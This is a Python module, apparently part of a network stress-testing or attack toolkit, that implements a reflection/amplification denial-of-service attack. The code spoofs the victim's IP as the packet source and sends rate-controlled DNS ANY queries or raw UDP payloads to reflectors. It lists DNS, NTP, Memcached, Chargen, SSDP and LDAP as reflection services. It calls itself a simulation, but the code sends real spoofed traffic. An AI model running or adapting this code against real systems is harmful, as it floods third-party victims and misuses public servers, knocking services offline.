import asyncio
import random
from typing import Any

import structlog

from attack.base import BaseAttacker
from core.rate_controller import GlobalRateController
from utils.packet import PacketCrafter

try:
    from scapy.all import DNS, DNSQR, IP, UDP, Raw

    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

logger = structlog.get_logger(__name__)

AMPLIFICATION_SERVICES = {
    "dns": (53, "DNS"),
    "ntp": (123, "NTP"),
    "memcached": (11211, "Memcached"),
    "chargen": (19, "Chargen"),
    "ssdp": (1900, "SSDP"),
    "ldap": (389, "LDAP"),
}


class AmplificationAttack(BaseAttacker):
    name = "amplification"
    description = "DNS/NTP/Memcached/SSDP amplification attack simulation"

    async def run(
        self,
        target: str = "",
        reflector_ip: str = "",
        reflector_port: int = 53,
        service: str = "dns",
        rate: int = 100,
        threads: int = 5,
        spoof_src: str = "",
        max_packets: int = 0,
        **kwargs: Any,
    ) -> None:
        if not PacketCrafter.PACKET_AVAILABLE:
            logger.error("scapy_required", message="Amplification attack requires scapy.")
            self.session.fail("scapy not available")
            return

        if not spoof_src:
            self.session.fail("amplification requires the explicitly approved target as spoof_src")
            return
        controller = GlobalRateController(rate)

        async def worker() -> None:
            while not self.session.is_stopped:
                await self.session._pause_event.wait()
                await controller.acquire()
                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()
                    return

                self.session.stats.requests_attempted += 1

                src_ip = spoof_src
                src_port = random.randint(1024, 65535)

                ip = IP(src=src_ip, dst=reflector_ip)
                udp = UDP(sport=src_port, dport=reflector_port)

                if service == "dns":
                    dns_query = DNS(rd=1, qd=DNSQR(qname="google.com", qtype="ANY"))
                    pkt = ip / udp / dns_query
                else:
                    pkt = ip / udp / Raw(load=b"\x00" * 64)

                packet_bytes = bytes(pkt)
                if PacketCrafter.send_raw(packet_bytes):
                    self.session.stats.packets_sent += 1
                    self.session.stats.packets_local_sent += 1
                    self.session.stats.bytes_sent += len(packet_bytes)
                else:
                    self.session.stats.errors += 1

                if max_packets and self.session.stats.requests_attempted >= max_packets:
                    self.session.stop()

        tasks = [asyncio.create_task(worker()) for _ in range(threads)]
        self.session._rate_samples = controller.samples

        try:
            await self.session.wait_for_stop()
        finally:
            for task in tasks:
                task.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
